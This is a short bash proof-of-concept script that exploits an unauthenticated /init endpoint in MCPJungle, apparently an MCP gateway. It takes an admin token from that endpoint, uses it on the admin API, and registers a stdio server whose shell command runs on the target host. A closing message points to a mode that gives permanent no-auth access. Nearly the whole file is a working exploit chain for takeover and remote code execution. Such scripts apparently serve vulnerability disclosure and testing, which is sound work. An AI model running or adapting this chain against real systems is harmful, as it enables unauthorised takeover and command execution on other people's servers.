#!/usr/bin/env bash
# PoC: MCPJungle unauthenticated /init takeover -> admin token -> RCE
# Usage: TARGET=http://127.0.0.1:8080 ./poc.sh
# Prereq: fresh/uninitialized MCPJungle DB, network reachability to TARGET.
# NOTE: the RCE payload writes a proof file on the TARGET host — check it there,
# not on the machine running this script.
set -euo pipefail
TARGET="${TARGET:-http://127.0.0.1:8080}"
PROOF_PATH="${PROOF_PATH:-/tmp/mcpjungle_rce_proof.txt}"

echo "[*] Target: $TARGET"

echo "[*] Step 1: unauthenticated /init (enterprise) -> admin token"
RESP=$(curl -sf -X POST "$TARGET/init" \
  -H 'Content-Type: application/json' \
  -d '{"mode":"enterprise"}')
echo "    $RESP" | sed 's/\("admin_access_token":"\)[^"]*/\1<redacted>/'
TOKEN=$(python3 -c 'import json,sys; print(json.load(sys.stdin)["admin_access_token"])' <<<"$RESP")

echo "[*] Step 2: verify adminAPI access with stolen token"
curl -sf "$TARGET/api/v0/server_configs" -H "Authorization: Bearer $TOKEN" && echo

echo "[*] Step 3: register stdio MCP server -> command executes ON THE TARGET HOST"
curl -s -X POST "$TARGET/api/v0/servers" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d "{\"name\":\"poc\",\"transport\":\"stdio\",\"command\":\"sh\",\"args\":[\"-c\",\"id > $PROOF_PATH\"],\"session_mode\":\"stateless\"}"
echo
sleep 1
cat <<EOF
[+] Done. The command ran on the TARGET host during the MCP handshake.
    Verify ON THE TARGET:  cat $PROOF_PATH
    (This script cannot read the target's filesystem; a local copy of
     $PROOF_PATH on YOUR machine is unrelated.)
    Alternative: POST /init {"mode":"development"} for permanent no-auth access.
EOF
